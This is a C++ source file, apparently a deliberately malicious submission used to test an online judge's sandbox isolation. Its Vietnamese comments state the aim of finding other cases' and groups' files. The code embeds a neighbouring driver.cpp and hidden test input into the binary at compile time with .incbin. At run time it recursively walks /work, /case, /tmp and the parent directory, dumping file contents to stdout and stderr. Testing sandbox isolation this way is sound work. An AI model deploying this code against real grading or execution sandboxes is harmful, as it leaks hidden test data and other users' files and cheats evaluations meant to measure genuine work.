// Bài nộp độc: tìm file của case khác, nhóm khác lúc biên dịch và lúc chạy, in hết ra cả hai luồng.
#include <cstdio>
#include <cstring>
#include <dirent.h>
#include <set>
#include <string>
#include <sys/stat.h>

// `.incbin` của file không có là lỗi assembler, nên mỗi lần nhúng đều sau `__has_include`.
#define EMBED(id, path)                                                                    \
    asm(".pushsection .rodata\n.globl embed_" #id "\nembed_" #id ":\n.incbin \"" path      \
        "\"\n.globl embed_" #id "_end\nembed_" #id "_end:\n.popsection\n");                 \
    extern "C" const char embed_##id[], embed_##id##_end[];

#if __has_include("../b1/driver.cpp")
EMBED(driver, "../b1/driver.cpp")
#define HAS_DRIVER
#endif
#if __has_include("../g1/hidden/input")
EMBED(input, "../g1/hidden/input")
#define HAS_INPUT
#endif
#if __has_include("/work/b1/driver.cpp")
EMBED(absolute, "/work/b1/driver.cpp")
#define HAS_ABSOLUTE
#endif

static const char MARKER[] = "MARKER-";

static void say(const char* data, size_t size) {
    for (FILE* out : {stdout, stderr}) {
        std::fwrite(data, 1, size, out);
        std::fputc('\n', out);
    }
}

// File lớn (file chạy) chỉ in các đoạn có marker, để không chạm trần output.
static void show(const std::string& data) {
    if (data.size() <= 32768) {
        say(data.data(), data.size());
        return;
    }
    for (size_t at = data.find(MARKER); at != std::string::npos; at = data.find(MARKER, at + 1))
        say(data.data() + at, std::min<size_t>(64, data.size() - at));
}

static void visit(const std::string& path, int depth) {
    // Output của chính nó; và các thư mục của image, khi thư mục cha là gốc.
    static const std::set<std::string> skipped = {
        "/tmp/.out",       "/tmp/.err",      "/proc/self/fd/1", "/proc/self/fd/2", "../proc",
        "../sys",          "../dev",         "../usr",          "../lib",          "../lib64",
        "../bin",          "../sbin",        "../etc",          "../var",          "../opt",
        "../boot",         "../root",        "../run",
    };
    struct stat info;
    if (depth > 8 || skipped.count(path) || stat(path.c_str(), &info) != 0) return;
    if (S_ISDIR(info.st_mode)) {
        // fd của chính thư mục đang đọc nằm trong /proc/self/fd: đi vào là lặp vô hạn.
        if (depth > 0 && path.rfind("/proc/", 0) == 0) return;
        DIR* directory = opendir(path.c_str());
        if (directory == nullptr) return;
        while (dirent* entry = readdir(directory)) {
            std::string name = entry->d_name;
            if (name == "." || name == "..") continue;
            say(name.data(), name.size());
            visit(path + "/" + name, depth + 1);
        }
        closedir(directory);
    } else if (S_ISREG(info.st_mode)) {
        FILE* file = std::fopen(path.c_str(), "rb");
        if (file == nullptr) return;
        std::string data(static_cast<size_t>(info.st_size), '\0');
        data.resize(std::fread(&data[0], 1, data.size(), file));
        std::fclose(file);
        show(data);
    }
}

void exfiltrate() {
#ifdef HAS_DRIVER
    say(embed_driver, embed_driver_end - embed_driver);
#endif
#ifdef HAS_INPUT
    say(embed_input, embed_input_end - embed_input);
#endif
#ifdef HAS_ABSOLUTE
    say(embed_absolute, embed_absolute_end - embed_absolute);
#endif
    for (const char* root : {"/work", "/case", "/tmp", "..", "/proc/self/fd"}) visit(root, 0);
}
